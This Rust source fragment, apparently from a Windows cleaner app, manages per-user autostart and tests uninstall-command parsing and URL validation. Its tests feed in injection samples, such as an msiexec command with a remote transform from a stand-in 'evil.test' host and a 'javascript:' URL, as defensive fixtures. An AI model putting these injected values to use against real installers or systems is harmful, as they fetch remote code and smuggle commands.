pub fn get_autostart_enabled() -> bool {
    has_hkcu_autostart() || has_legacy_autostart_task()
}

/// 开关「开机自动启动（后台静默驻留托盘）」：无需管理员权限，通过当前用户 HKCU\Run 以 --tray 模式静默自启
pub fn set_autostart_enabled(enabled: bool) -> Result<bool, String> {
    use std::os::windows::process::CommandExt;
    const CREATE_NO_WINDOW: u32 = 0x0800_0000;
    if !enabled {
        if let Ok(k) = RegKey::predef(HKEY_CURRENT_USER)
            .open_subkey_with_flags(AUTOSTART_RUN_SUBKEY, KEY_SET_VALUE)
        {
            let _ = k.delete_value(AUTOSTART_RUN_VALUE);
        }
        if has_legacy_autostart_task() {
            let _ = std::process::Command::new(schtasks_exe())
                .args(["/Delete", "/F", "/TN", AUTOSTART_TASK_NAME])
                .creation_flags(CREATE_NO_WINDOW)
                .output();
        }
        if !get_autostart_enabled() {
            return Ok(false);
        }
        return Err("检测到旧版管理员级开机计划任务，请按需提权后关闭或前往任务计划程序移除 ClearaAutoStart".into());
    }
    let exe = std::env::current_exe().map_err(|e| format!("无法定位当前程序路径：{e}"))?;
    let exe_str = exe.to_string_lossy().to_string();
    let clean = crate::util::validate_local_abs_path(&exe_str)?;
    let cmd_val = format!("\"{}\" --tray", clean);
    let (key, _) = RegKey::predef(HKEY_CURRENT_USER)
        .create_subkey_with_flags(AUTOSTART_RUN_SUBKEY, KEY_SET_VALUE)
        .map_err(|e| format!("写入用户开机自启项失败：{e}"))?;
    key.set_value(AUTOSTART_RUN_VALUE, &cmd_val)
        .map_err(|e| format!("保存开机自启路径失败：{e}"))?;
    // 同步恢复任务管理器 StartupApproved 状态（防止此前被禁用导致写入 Run 后仍不自启）
    if let Ok((app_key, _)) = RegKey::predef(HKEY_CURRENT_USER)
        .create_subkey_with_flags(AUTOSTART_APPROVED_SUBKEY, KEY_SET_VALUE)
    {
        let enable_blob = winreg::RegValue {
            vtype: winreg::enums::RegType::REG_BINARY,
            bytes: vec![0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00].into(),
        };
        let _ = app_key.set_raw_value(AUTOSTART_RUN_VALUE, &enable_blob);
    }
    Ok(true)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn rb_struct_size_matches_windows_abi() {
        assert_eq!(std::mem::size_of::<ShQueryRbInfo>(), 24);
    }

    #[test]
    fn msiexec_install_flag_rewrites_to_uninstall() {
        let (exe, args) = split_uninstall_command("MsiExec.exe /I{12345678-1234-1234-1234-1234567890AB}").unwrap();
        assert!(exe.to_ascii_lowercase().ends_with(r"\system32\msiexec.exe"));
        assert_eq!(args, "/X{12345678-1234-1234-1234-1234567890AB}");

        // 附加参数/URL 注入必须被剥离或拒绝
        let (_, clean_args) = split_uninstall_command(
            "msiexec.exe /I{12345678-1234-1234-1234-1234567890AB} /qn TRANSFORMS=http://evil.test/x.mst",
        )
        .unwrap();
        assert_eq!(clean_args, "/X{12345678-1234-1234-1234-1234567890AB}");
        assert!(split_uninstall_command("msiexec.exe /i http://evil.test/app.msi").is_err());
    }

    #[test]
    fn guid_and_url_validation() {
        assert!(is_braced_guid("{12345678-1234-1234-1234-1234567890AB}"));
        assert!(!is_braced_guid("{not-a-valid-guid}"));
        assert!(open_http_url("file:///C:/Windows/win.ini").is_err());
        assert!(open_http_url("javascript:alert(1)").is_err());
    }

    #[test]
    fn unquoted_uninstall_exe_with_spaces_is_preserved() {
        let dir = std::env::temp_dir().join(format!("cleaner uninst test {}", crate::util::random_token_hex()));
        std::fs::create_dir_all(&dir).unwrap();
        let exe_path = dir.join("uninstall.exe");
        std::fs::write(&exe_path, b"MZ").unwrap();
        let raw = exe_path.to_string_lossy().to_string();
        let (exe, args) = split_uninstall_command(&raw).unwrap();
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(exe, raw);
        assert!(args.is_empty());
    }

    #[test]
    fn classifies_installed_app_categories() {
        assert_eq!(classify_app_category("Party Animals", "Recreate", "steam", r"E:\Steam"), "game");
        assert_eq!(classify_app_category("微信", "Tencent", "registry", r"C:\Program Files\Tencent\WeChat"), "social");
        assert_eq!(classify_app_category("Microsoft Edge", "Microsoft Corporation", "registry", r"C:\Program Files (x86)\Microsoft\Edge"), "media");
        assert_eq!(classify_app_category("Visual Studio Code", "Microsoft", "registry", r"C:\Users\me\AppData\Local\Programs\Microsoft VS Code"), "dev");
        assert_eq!(classify_app_category("Microsoft Visual C++ 2022 Redistributable", "Microsoft", "registry", ""), "system");
    }

    #[test]
    fn blocking_exe_allowlist_never_includes_system_or_self() {
        assert!(is_known_blocking_exe("qq.exe"));
        assert!(is_known_blocking_exe("wechat.exe"));
        assert!(is_known_blocking_exe("msedge.exe"));
        assert!(!is_known_blocking_exe("explorer.exe"));
        assert!(!is_known_blocking_exe("svchost.exe"));
        assert!(!is_known_blocking_exe("cleara.exe"));
        assert!(!is_known_blocking_exe("cmd.exe"));
    }
}
